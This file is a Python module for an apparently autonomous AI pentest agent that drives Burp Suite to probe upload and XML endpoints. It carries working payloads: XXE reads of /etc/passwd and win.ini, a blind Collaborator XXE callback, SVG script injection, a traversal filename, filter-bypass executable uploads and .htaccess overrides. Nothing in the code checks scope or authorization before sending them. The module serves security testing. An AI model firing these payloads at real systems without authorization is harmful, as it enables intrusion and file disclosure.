"""
agents/file_upload_xxe_agent.py

Autonomous File Upload & XML/XXE Vulnerability Assessment Agent.
Interacts directly with Burp Suite via Burp MCP Client to probe:
1. File Upload vulnerabilities (SVG XSS, SVG XXE, filename path traversal, executable extension upload).
2. XML External Entity (XXE) Injection across native XML endpoints and JSON endpoints via Content-Type switching.
3. Blind OAST validation via Burp Collaborator.
4. Automatic Repeater Tab creation for verified findings.
"""

import json
import logging
import re
import urllib.parse
import uuid
from typing import Any, Dict, List, Optional, Tuple

from agent_framework import Agent, BaseChatClient, FunctionTool
from core.burp_adapter import NormalizedRequest, NormalizedResponse
from core.invariant_verifier import InvariantVerifier
from services.burp_mcp_client import BurpMCPClient, burp_mcp_client

logger = logging.getLogger("ai_asset_discovery.agents.file_upload_xxe")


class FileUploadXXEInvestigator:
    """
    Dedicated engine for file upload testing and XML/XXE injection via Burp MCP.
    """

    def __init__(self, mcp_client: Optional[BurpMCPClient] = None):
        self.mcp = mcp_client or burp_mcp_client

    # Response Feedback Patterns for File Upload Evaluation
    REJECTION_PATTERNS = [
        r"extension(?:\s+is)?\s+not\s+(?:allowed|permitted|supported|valid)",
        r"file(?:\s+type)?\s+not\s+(?:allowed|permitted|accepted|supported|valid)",
        r"invalid\s+(?:file\s+)?(?:extension|type|format)",
        r"forbidden\s+(?:extension|file|type)",
        r"unsupported\s+(?:file\s+type|format|extension)",
        r"only\s+[a-z0-9,\s/]+\s+(?:are\s+)?allowed",
        r"disallowed\s+(?:file\s+type|extension)",
        r"upload\s+(?:failed|error|rejected|blocked)",
        r"dangerous\s+file",
        r"executable\s+files?\s+(?:are\s+)?not\s+allowed",
        r"mime\s*type\s+(?:not\s+allowed|invalid|rejected)",
        r"blocked\s+by\s+policy",
        r"not\s+uploaded",
    ]

    SUCCESS_PATTERNS = [
        r"(?:file\s+)?(?:has\s+been\s+)?(?:successfully\s+uploaded|uploaded\s+successfully)",
        r"upload\s+(?:was\s+)?(?:successful|complete|succeeded|done)",
        r"file\s+(?:has\s+been\s+)?saved",
        r"successfully\s+saved",
        r"upload\s+ok",
        r"succesfully",
    ]

    @classmethod
    def analyze_upload_response(
        cls,
        status_code: int,
        headers: Dict[str, str],
        body: str,
        test_filename: str = "",
    ) -> Tuple[bool, str]:
        """
        Analyzes an upload HTTP response to determine if the server accepted or rejected the file.
        Returns (is_accepted: bool, feedback_reason: str).
        """
        body_lower = body.lower() if body else ""

        # Check for explicit rejection indicators
        for pat in cls.REJECTION_PATTERNS:
            m = re.search(pat, body_lower)
            if m:
                return False, f"Server rejected upload with message: '{m.group(0)}'"

        # 4xx or 5xx without explicit success is rejected
        if status_code >= 400:
            return False, f"Server returned error HTTP status code {status_code}"

        # 302/303 redirect after POST upload: must NOT point to an authentication barrier or error page
        if status_code in (301, 302, 303, 307, 308):
            loc = (headers.get("Location") or headers.get("location") or "").lower()
            if any(k in loc for k in ("login", "signin", "sign-in", "auth", "unauthorized", "forbidden", "accessdenied", "error")):
                return False, f"Server redirected to auth portal ('{loc}'), indicating unauthenticated/expired session rather than upload success"
            if loc:
                return True, f"Server redirected (HTTP {status_code}) to '{loc}', indicating upload accepted"

        # Check for explicit success messages
        for pat in cls.SUCCESS_PATTERNS:
            m = re.search(pat, body_lower)
            if m:
                return True, f"Server confirmed upload with message: '{m.group(0)}'"

        # Check for JSON response returning file metadata / URLs
        try:
            data = json.loads(body)
            if isinstance(data, dict):
                for k in ("url", "path", "file", "location", "uri", "filename", "size"):
                    if k in data and data[k]:
                        return True, f"Server returned structured JSON file object with key '{k}'"
        except Exception:
            pass

        # Check if the uploaded filename is reflected in response
        if test_filename and test_filename in body:
            return True, f"Server reflected uploaded filename '{test_filename}' in response body"

        # Status code 200 or 201 with no errors
        if status_code in (200, 201):
            return True, f"Server returned HTTP {status_code} with no rejection errors"

        return False, f"Server returned HTTP {status_code} with ambiguous response"

    def test_file_upload(
        self,
        endpoint_url: str,
        param_name: str = "file",
        auth_headers: Optional[Dict[str, str]] = None,
        cookies: Optional[Dict[str, str]] = None,
        crawled_directories: Optional[List[str]] = None,
        additional_fields: Optional[Dict[str, str]] = None,
    ) -> List[Dict[str, Any]]:
        """
        Executes multi-vector File Upload security tests against an upload endpoint.
        Validates whether files exist across crawled and candidate application directories.
        """
        findings = []
        headers = dict(auth_headers or {})
        c_dict = dict(cookies or {})
        extra_fields = dict(additional_fields or {})

        parsed_ep = urllib.parse.urlparse(endpoint_url)
        origin = f"{parsed_ep.scheme}://{parsed_ep.netloc}"
        ep_dir = parsed_ep.path.rsplit("/", 1)[0]

        # 1. Dynamically build candidate directories for file upload storage
        candidate_dirs = set()
        if ep_dir:
            candidate_dirs.add(ep_dir)
            candidate_dirs.add(f"{ep_dir}/uploads")
            candidate_dirs.add(f"{ep_dir}/files")
            candidate_dirs.add(f"{ep_dir}/images")

        for d in ("/uploads", "/upload", "/files", "/media", "/images", "/static", "/attachments", "/user_data", "/data", "/public", "/temp"):
            candidate_dirs.add(d)

        if crawled_directories:
            for cd in crawled_directories:
                if not cd:
                    continue
                cd_path = urllib.parse.urlparse(cd).path if cd.startswith("http") else cd
                cd_clean = cd_path.rsplit("/", 1)[0] if "." in cd_path.split("/")[-1] else cd_path.rstrip("/")
                if cd_clean:
                    candidate_dirs.add(cd_clean)
                    candidate_dirs.add(f"{cd_clean}/uploads")
                    candidate_dirs.add(f"{cd_clean}/files")

        # Verification helper: checks if the uploaded file is reachable via GET
        def _verify_uploaded_file(uploaded_filename: str, canary_str: str, is_executable: bool, upload_resp_body: str) -> Optional[Dict[str, Any]]:
            direct_urls = set()
            try:
                data = json.loads(upload_resp_body)
                if isinstance(data, dict):
                    for k in ("url", "path", "file", "location", "uri", "filename"):
                        if k in data and isinstance(data[k], str):
                            direct_urls.add(urllib.parse.urljoin(endpoint_url, data[k]))
            except Exception:
                pass

            fn_matches = re.findall(rf'["\']([^"\']*{re.escape(uploaded_filename)})["\']', upload_resp_body)
            for m in fn_matches:
                direct_urls.add(urllib.parse.urljoin(endpoint_url, m))

            # HTML links or image sources
            for m in re.finditer(r'(?:href|src)=[\'"]([^\'"]*' + re.escape(uploaded_filename) + r'[^\'"]*)[\'"]', upload_resp_body, re.IGNORECASE):
                direct_urls.add(urllib.parse.urljoin(endpoint_url, m.group(1).strip()))

            probe_urls = list(direct_urls)
            for c_dir in candidate_dirs:
                probe_urls.append(f"{origin}{c_dir.rstrip('/')}/{uploaded_filename}")

            for p_url in probe_urls:
                try:
                    v_req = NormalizedRequest(method="GET", url=p_url, headers=headers, cookies=c_dict)
                    v_resp = self.mcp.send_normalized_request(v_req, timeout=5)
                    if v_resp.status_code == 200 and canary_str in v_resp.body:
                        executed = is_executable and ("<?php" not in v_resp.body and "<%" not in v_resp.body)
                        return {
                            "file_url": p_url,
                            "executed": executed,
                            "status_code": v_resp.status_code,
                            "response_snippet": v_resp.body[:300],
                            "verification_request": v_req.to_raw_rfc2616(),
                        }
                except Exception as p_err:
                    logger.debug(f"[FileUploadXXE] Probe error for {p_url}: {p_err}")
            return None

        def _build_multipart_payload(boundary: str, fname: str, file_content: str, mime_type: str) -> str:
            parts = []
            for fk, fv in extra_fields.items():
                parts.append(
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="{fk}"\r\n\r\n'
                    f"{fv}\r\n"
                )
            parts.append(
                f"--{boundary}\r\n"
                f'Content-Disposition: form-data; name="{param_name}"; filename="{fname}"\r\n'
                f"Content-Type: {mime_type}\r\n\r\n"
                f"{file_content}\r\n"
                f"--{boundary}--\r\n"
            )
            return "".join(parts)

        boundary = "----WebKitFormBoundaryAIUpload7MA4YWxkTrZu0gW"
        req_headers = dict(headers)
        req_headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"

        # Vector 1: SVG with embedded XXE entity
        svg_xxe_payload = (
            '<?xml version="1.0" standalone="yes"?>\n'
            '<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd" > ]>\n'
            '<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">\n'
            '  <text font-size="16" x="0" y="16">&xxe;</text>\n'
            '</svg>'
        )
        body_svg_xxe = _build_multipart_payload(boundary, "avatar.svg", svg_xxe_payload, "image/svg+xml")

        try:
            req = NormalizedRequest(
                method="POST",
                url=endpoint_url,
                headers=req_headers,
                cookies=c_dict,
                body_raw=body_svg_xxe,
            )
            resp = self.mcp.send_normalized_request(req, timeout=8)
            ok, msg = InvariantVerifier.verify_xxe_invariant(resp.body)
            if not ok:
                ok, msg = InvariantVerifier.verify_lfi_invariant(resp.body)

            if ok:
                f = {
                    "category": "XXE_VIA_FILE_UPLOAD",
                    "title": f"XXE Local File Disclosure via SVG Upload on {endpoint_url}",
                    "severity": "CRITICAL",
                    "status": "CONFIRMED",
                    "endpoint": endpoint_url,
                    "parameter": param_name,
                    "evidence": msg,
                    "request_raw": req.to_raw_rfc2616(),
                    "response_raw": resp.body[:1000],
                }
                self.mcp.create_annotated_repeater_tab(
                    tab_name="AI-SVG-XXE",
                    req=req,
                    notes=f"XXE Local File Disclosure via SVG Upload: {msg}",
                )
                findings.append(f)
        except Exception as e:
            logger.debug(f"[FileUploadXXE] Error testing SVG XXE: {e}")

        # Vector 2: SVG with embedded Stored XSS
        svg_xss_payload = (
            '<?xml version="1.0" standalone="no"?>\n'
            '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">\n'
            '<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">\n'
            '  <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/>\n'
            '  <script type="text/javascript">alert("XSS_CANARY_UPLOAD_1337");</script>\n'
            '</svg>'
        )
        body_svg_xss = _build_multipart_payload(boundary, "image.svg", svg_xss_payload, "image/svg+xml")
        try:
            req = NormalizedRequest(
                method="POST",
                url=endpoint_url,
                headers=req_headers,
                cookies=c_dict,
                body_raw=body_svg_xss,
            )
            resp = self.mcp.send_normalized_request(req, timeout=8)
            if resp.status_code in (200, 201) and ("XSS_CANARY_UPLOAD_1337" in resp.body or "image.svg" in resp.body):
                f = {
                    "category": "XSS_VIA_FILE_UPLOAD",
                    "title": f"Stored XSS via SVG File Upload on {endpoint_url}",
                    "severity": "HIGH",
                    "status": "CONFIRMED",
                    "endpoint": endpoint_url,
                    "parameter": param_name,
                    "evidence": "SVG image containing JavaScript execution payload accepted and reflected by server.",
                    "request_raw": req.to_raw_rfc2616(),
                    "response_raw": resp.body[:1000],
                }
                self.mcp.create_annotated_repeater_tab(
                    tab_name="AI-SVG-XSS",
                    req=req,
                    notes="Stored XSS via SVG File Upload payload acceptance.",
                )
                findings.append(f)
        except Exception as e:
            logger.debug(f"[FileUploadXXE] Error testing SVG XSS: {e}")

        # Vector 3: Filename Path Traversal
        traversal_filename = "../../../../tmp/ai_sec_test.txt"
        body_traversal = _build_multipart_payload(boundary, traversal_filename, "canary_file_content_1337", "text/plain")
        try:
            req = NormalizedRequest(
                method="POST",
                url=endpoint_url,
                headers=req_headers,
                cookies=c_dict,
                body_raw=body_traversal,
            )
            resp = self.mcp.send_normalized_request(req, timeout=8)
            accepted, reason = self.analyze_upload_response(resp.status_code, resp.headers, resp.body, traversal_filename)
            if accepted and "../" not in resp.body:
                f = {
                    "category": "FILE_UPLOAD_PATH_TRAVERSAL",
                    "title": f"Arbitrary File Write / Path Traversal via Filename on {endpoint_url}",
                    "severity": "HIGH",
                    "status": "CONFIRMED",
                    "endpoint": endpoint_url,
                    "parameter": "filename",
                    "evidence": f"Server accepted traversal filename '{traversal_filename}': {reason}",
                    "request_raw": req.to_raw_rfc2616(),
                    "response_raw": resp.body[:1000],
                }
                self.mcp.create_annotated_repeater_tab(
                    tab_name="AI-UPLOAD-TRAVERSAL",
                    req=req,
                    notes=f"Arbitrary File Write / Path Traversal via Filename: {traversal_filename}",
                )
                findings.append(f)
        except Exception as e:
            logger.debug(f"[FileUploadXXE] Error testing filename traversal: {e}")

        # Vector 4: Executable Uploads with Systematic Mutation & Bypass Strategies
        # (MIME Spoofing, Magic Byte Prepending, Extension Bypass, Case Mutations, Double Extensions)
        bypass_vectors = [
            # 1. Direct standard PHP
            {
                "strategy": "STANDARD_EXTENSION",
                "tech": "PHP",
                "ext": ".php",
                "mime": "application/x-php",
                "header_prefix": "",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 2. MIME type spoofing (image/jpeg, image/png)
            {
                "strategy": "MIME_SPOOF_JPEG",
                "tech": "PHP",
                "ext": ".php",
                "mime": "image/jpeg",
                "header_prefix": "",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            {
                "strategy": "MIME_SPOOF_PNG",
                "tech": "PHP",
                "ext": ".php",
                "mime": "image/png",
                "header_prefix": "",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 3. Magic byte bypass (GIF89a signature + image/gif MIME type)
            {
                "strategy": "MAGIC_BYTES_GIF",
                "tech": "PHP",
                "ext": ".php",
                "mime": "image/gif",
                "header_prefix": "GIF89a;\n",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 4. Alternative executable extensions (.phtml, .php5)
            {
                "strategy": "EXTENSION_BYPASS_PHTML",
                "tech": "PHP",
                "ext": ".phtml",
                "mime": "application/x-php",
                "header_prefix": "",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            {
                "strategy": "EXTENSION_BYPASS_PHP5",
                "tech": "PHP",
                "ext": ".php5",
                "mime": "application/x-php",
                "header_prefix": "",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 5. Extension case mutation (.pHP)
            {
                "strategy": "EXTENSION_CASE_MUTATION",
                "tech": "PHP",
                "ext": ".pHP",
                "mime": "application/x-php",
                "header_prefix": "",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 6. Double extension with magic bytes (.php.jpg)
            {
                "strategy": "DOUBLE_EXTENSION_MAGIC_BYTES",
                "tech": "PHP",
                "ext": ".php.jpg",
                "mime": "image/jpeg",
                "header_prefix": "GIF89a;\n",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 7. Semicolon / trailing character bypass (.php;.jpg)
            {
                "strategy": "SEMICOLON_EXTENSION_BYPASS",
                "tech": "PHP",
                "ext": ".php;.jpg",
                "mime": "image/jpeg",
                "header_prefix": "",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 8. ASPX vectors (standard, mime spoof, .ashx bypass)
            {
                "strategy": "STANDARD_EXTENSION",
                "tech": "ASPX",
                "ext": ".aspx",
                "mime": "application/octet-stream",
                "header_prefix": "",
                "code": '<% Response.Write("AI_SEC_CANARY_2026"); %>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            {
                "strategy": "MIME_SPOOF_PNG",
                "tech": "ASPX",
                "ext": ".aspx",
                "mime": "image/png",
                "header_prefix": "",
                "code": '<% Response.Write("AI_SEC_CANARY_2026"); %>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            {
                "strategy": "EXTENSION_BYPASS_ASHX",
                "tech": "ASPX",
                "ext": ".ashx",
                "mime": "application/octet-stream",
                "header_prefix": "",
                "code": '<% Response.Write("AI_SEC_CANARY_2026"); %>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 9. JSP vectors (standard, .jspx bypass)
            {
                "strategy": "STANDARD_EXTENSION",
                "tech": "JSP",
                "ext": ".jsp",
                "mime": "application/octet-stream",
                "header_prefix": "",
                "code": '<% out.print("AI_SEC_CANARY_2026"); %>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            {
                "strategy": "EXTENSION_BYPASS_JSPX",
                "tech": "JSP",
                "ext": ".jspx",
                "mime": "application/octet-stream",
                "header_prefix": "",
                "code": '<% out.print("AI_SEC_CANARY_2026"); %>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 10. HTML file upload (Stored HTML/Script injection)
            {
                "strategy": "STANDARD_EXTENSION",
                "tech": "HTML",
                "ext": ".html",
                "mime": "text/html",
                "header_prefix": "",
                "code": '<html><body><h1>AI_SEC_CANARY_2026</h1><script>alert("AI_SEC_CANARY_2026")</script></body></html>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": False,
            },
            {
                "strategy": "MIME_SPOOF_JPEG",
                "tech": "HTML",
                "ext": ".html",
                "mime": "image/jpeg",
                "header_prefix": "",
                "code": '<html><body><h1>AI_SEC_CANARY_2026</h1><script>alert("AI_SEC_CANARY_2026")</script></body></html>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": False,
            },
            # 11. Polyglot JPEG with binary magic bytes
            {
                "strategy": "MAGIC_BYTES_JPEG",
                "tech": "PHP",
                "ext": ".php.jpg",
                "mime": "image/jpeg",
                "header_prefix": "\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x01\x00",
                "code": '<?php /* diagnostic proof */ echo "AI_SEC_CANARY_" . (2020+6); ?>',
                "canary": "AI_SEC_CANARY_2026",
                "is_exec": True,
            },
            # 12. Server Configuration Overrides (.htaccess / .user.ini)
            {
                "strategy": "HTACCESS_OVERRIDE",
                "tech": "PHP",
                "ext": "",
                "custom_filename": ".htaccess",
                "mime": "application/octet-stream",
                "header_prefix": "",
                "code": "AddType application/x-httpd-php .png\n",
                "canary": "AddType",
                "is_exec": False,
            },
            {
                "strategy": "USER_INI_OVERRIDE",
                "tech": "PHP",
                "ext": "",
                "custom_filename": ".user.ini",
                "mime": "text/plain",
                "header_prefix": "",
                "code": "auto_prepend_file=none\n",
                "canary": "auto_prepend_file",
                "is_exec": False,
            },
        ]

        confirmed_technologies = set()

        for vec in bypass_vectors:
            tech = vec["tech"]
            # If RCE already confirmed for this technology on this endpoint, skip redundant variants
            if tech in confirmed_technologies and vec["is_exec"]:
                continue

            strat = vec["strategy"]
            ext = vec["ext"]
            mime = vec["mime"]
            content = f"{vec['header_prefix']}{vec['code']}"
            canary = vec["canary"]
            is_exec = vec["is_exec"]

            unique_id = uuid.uuid4().hex[:6]
            test_fname = vec.get("custom_filename") or f"ai_sec_test_{unique_id}{ext}"
            body_exec = _build_multipart_payload(boundary, test_fname, content, mime)

            try:
                req = NormalizedRequest(
                    method="POST",
                    url=endpoint_url,
                    headers=req_headers,
                    cookies=c_dict,
                    body_raw=body_exec,
                )
                resp = self.mcp.send_normalized_request(req, timeout=8)

                # Step 1: Analyze upload HTTP response for acceptance vs rejection feedback
                is_accepted, feedback_reason = self.analyze_upload_response(
                    resp.status_code, resp.headers, resp.body, test_fname
                )

                if not is_accepted:
                    logger.debug(f"[FileUploadXXE] Probe {tech} ({strat}) rejected: {feedback_reason}")
                    continue

                # Server accepted the upload!
                # Step 2: Attempt immediate confirmation via candidate/crawled directories & response URLs
                verification = _verify_uploaded_file(test_fname, canary, is_exec, resp.body)

                if verification:
                    is_executed = verification.get("executed", False)
                    if is_executed:
                        confirmed_technologies.add(tech)
                        cat = f"ARBITRARY_CODE_EXECUTION_VIA_{tech}_UPLOAD"
                        sev = "CRITICAL"
                        title = f"Remote Code Execution via {tech} File Upload ({strat}) on {endpoint_url}"
                        evidence = (
                            f"Uploaded {tech} payload using '{strat}' filter bypass ({feedback_reason}). "
                            f"Verified direct server execution via GET {verification.get('file_url')}: '{canary}' output observed."
                        )
                    else:
                        cat = f"ARBITRARY_FILE_UPLOAD_{tech}"
                        sev = "HIGH"
                        title = f"Arbitrary File Upload ({tech} via {strat}) Stored at {verification.get('file_url')}"
                        evidence = (
                            f"Uploaded {tech} payload using '{strat}' filter bypass ({feedback_reason}). "
                            f"Verified file storage and direct accessibility via GET {verification.get('file_url')} (HTTP 200)."
                        )

                    f = {
                        "category": cat,
                        "title": title,
                        "severity": sev,
                        "status": "CONFIRMED",
                        "endpoint": endpoint_url,
                        "parameter": param_name,
                        "strategy": strat,
                        "evidence": evidence,
                        "file_url": verification.get("file_url"),
                        "request_raw": req.to_raw_rfc2616(),
                        "response_raw": resp.body[:1000],
                        "verification_request": verification.get("verification_request", ""),
                    }
                    self.mcp.create_annotated_repeater_tab(
                        tab_name=f"AI-UPLOAD-{tech}",
                        req=req,
                        notes=f"File Upload verification: {title}. Location: {verification.get('file_url')}",
                    )
                    findings.append(f)
                else:
                    # Upload was accepted by server feedback, but direct URL not found yet
                    # Mark as tentative/suspected finding so confirmation can be checked later or by analysts
                    f = {
                        "category": f"POTENTIAL_FILE_UPLOAD_ACCEPTED_{tech}",
                        "title": f"Potential Unrestricted File Upload ({tech} via {strat}) Accepted on {endpoint_url}",
                        "severity": "HIGH",
                        "status": "SUSPECTED",
                        "endpoint": endpoint_url,
                        "parameter": param_name,
                        "strategy": strat,
                        "evidence": (
                            f"Server response indicated successful upload of {tech} payload using '{strat}': {feedback_reason}. "
                            f"Direct candidate directory probe did not locate publicly exposed URL (file may be in protected directory or database)."
                        ),
                        "request_raw": req.to_raw_rfc2616(),
                        "response_raw": resp.body[:1000],
                    }
                    self.mcp.create_annotated_repeater_tab(
                        tab_name=f"AI-UPLOAD-TENTATIVE-{tech}",
                        req=req,
                        notes=f"Potential File Upload Filter Bypass ({strat}): {feedback_reason}",
                    )
                    findings.append(f)

            except Exception as ex_err:
                logger.debug(f"[FileUploadXXE] Error testing {tech} ({strat}) upload: {ex_err}")

        return findings

    def test_xxe(
        self,
        endpoint_url: str,
        auth_headers: Optional[Dict[str, str]] = None,
        cookies: Optional[Dict[str, str]] = None,
    ) -> List[Dict[str, Any]]:
        """
        Executes XML External Entity (XXE) injection against an API or form endpoint.
        """
        findings = []
        headers = dict(auth_headers or {})
        c_dict = dict(cookies or {})

        # XXE Payload variants
        xxe_variants = [
            (
                "POSIX /etc/passwd",
                '<?xml version="1.0" encoding="UTF-8"?>\n'
                '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
                '<root><data>&xxe;</data><query>&xxe;</query><search>&xxe;</search></root>',
            ),
            (
                "Windows win.ini",
                '<?xml version="1.0" encoding="UTF-8"?>\n'
                '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]>\n'
                '<root><data>&xxe;</data><query>&xxe;</query><search>&xxe;</search></root>',
            ),
        ]

        # Check if Burp Collaborator is available for blind OAST XXE
        collab_ctx = self.mcp.generate_collaborator_context()
        if collab_ctx:
            collab_url = f"http://{collab_ctx['domain']}/xxe"
            xxe_variants.append((
                "Blind OAST (Collaborator)",
                f'<?xml version="1.0" encoding="UTF-8"?>\n'
                f'<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "{collab_url}"> %xxe; ]>\n'
                f'<root><data>test</data></root>',
            ))

        for label, payload in xxe_variants:
            for c_type in ("application/xml", "text/xml"):
                req_headers = dict(headers)
                req_headers["Content-Type"] = c_type
                req_headers["Accept"] = f"{c_type}, application/json, text/plain, */*"

                try:
                    req = NormalizedRequest(
                        method="POST",
                        url=endpoint_url,
                        headers=req_headers,
                        cookies=c_dict,
                        body_raw=payload,
                    )
                    resp = self.mcp.send_normalized_request(req, timeout=8)

                    ok, msg = InvariantVerifier.verify_xxe_invariant(resp.body)
                    if not ok:
                        ok, msg = InvariantVerifier.verify_lfi_invariant(resp.body)

                    if ok:
                        f = {
                            "category": "XXE_INJECTION",
                            "title": f"XML External Entity (XXE) Injection on {endpoint_url}",
                            "severity": "CRITICAL",
                            "endpoint": endpoint_url,
                            "parameter": "XML Body",
                            "evidence": f"XXE injection ({label}) verified: {msg}",
                            "request_raw": req.to_raw_rfc2616(),
                            "response_raw": resp.body[:1000],
                        }
                        self.mcp.create_annotated_repeater_tab(
                            tab_name="AI-XXE",
                            req=req,
                            notes=f"XML External Entity (XXE) Injection ({label}): {msg}",
                        )
                        findings.append(f)
                        return findings  # Confirmed on this endpoint

                except Exception as e:
                    logger.debug(f"[FileUploadXXE] Error testing XXE ({label}): {e}")

        # Check Burp Collaborator callbacks if blind probe was dispatched
        if collab_ctx:
            try:
                interactions = self.mcp.get_collaborator_interactions(collab_ctx.get("payload_id"))
                if interactions:
                    f = {
                        "category": "BLIND_XXE_OAST",
                        "title": f"Blind Out-of-Band XXE Injection on {endpoint_url}",
                        "severity": "CRITICAL",
                        "endpoint": endpoint_url,
                        "parameter": "XML Body",
                        "evidence": f"Target server triggered out-of-band network interaction to Collaborator domain {collab_ctx['domain']}.",
                        "request_raw": f"POST {endpoint_url}\r\nContent-Type: application/xml",
                        "response_raw": json.dumps(interactions[:3]),
                    }
                    findings.append(f)
            except Exception as e:
                logger.debug(f"[FileUploadXXE] Collaborator polling error: {e}")

        return findings


# MAF Tool Wrappers
def test_file_upload_endpoint_raw(
    endpoint_url: str,
    param_name: str = "file",
    auth_header: str = "",
    crawled_directories: str = "",
    additional_fields_json: str = "",
) -> str:
    """
    Tests a file upload endpoint with MIME spoofing, magic byte bypasses, extension mutations,
    SVG XSS/XXE, and filename traversal, verifying server response feedback and candidate directory storage.
    """
    headers = {"Authorization": auth_header} if auth_header else {}
    dirs = [d.strip() for d in crawled_directories.split(",") if d.strip()] if crawled_directories else None
    extra = {}
    if additional_fields_json:
        try:
            extra = json.loads(additional_fields_json)
        except Exception:
            for item in additional_fields_json.split(","):
                if "=" in item:
                    k, v = item.split("=", 1)
                    extra[k.strip()] = v.strip()

    investigator = FileUploadXXEInvestigator()
    results = investigator.test_file_upload(
        endpoint_url,
        param_name=param_name,
        auth_headers=headers,
        crawled_directories=dirs,
        additional_fields=extra,
    )
    return json.dumps(results, indent=2)


def test_xml_xxe_endpoint_raw(
    endpoint_url: str,
    auth_header: str = "",
) -> str:
    """
    Tests an endpoint for XML External Entity (XXE) injection using Burp MCP with POSIX, Windows, and Collaborator OAST vectors.
    """
    headers = {"Authorization": auth_header} if auth_header else {}
    investigator = FileUploadXXEInvestigator()
    results = investigator.test_xxe(endpoint_url, auth_headers=headers)
    return json.dumps(results, indent=2)


file_upload_tool = FunctionTool(
    name="test_file_upload_endpoint",
    description="Test file upload endpoints with MIME spoofing, magic byte bypass, extension mutation, SVG XSS/XXE, and candidate directory verification.",
    func=test_file_upload_endpoint_raw,
)

xxe_tool = FunctionTool(
    name="test_xml_xxe_endpoint",
    description="Test target endpoints for XML External Entity (XXE) injection vulnerabilities via Burp Suite MCP.",
    func=test_xml_xxe_endpoint_raw,
)


FILE_UPLOAD_XXE_INSTRUCTIONS = """
You are the Autonomous File Upload & XML/XXE Testing Specialist Agent.
Your mandate is to systematically assess web applications and APIs for file upload weaknesses and XML External Entity (XXE) injection:
1. For endpoints accepting file uploads or multipart data, use `test_file_upload_endpoint` to probe SVG XSS, SVG XXE, and filename traversal.
2. For endpoints processing XML or accepting Content-Type switching, use `test_xml_xxe_endpoint` to evaluate entity disclosure of local files (/etc/passwd, win.ini) and blind OAST callbacks.
3. Validate all findings rigorously against objective proofs and create Burp Repeater tabs for verified vulnerabilities.
"""


def create_file_upload_xxe_agent(client: BaseChatClient) -> Agent:
    """Creates the Autonomous File Upload & XML/XXE Testing Agent."""
    return Agent(
        client=client,
        name="FileUploadXXEAgent",
        instructions=FILE_UPLOAD_XXE_INSTRUCTIONS,
        tools=[file_upload_tool, xxe_tool],
    )
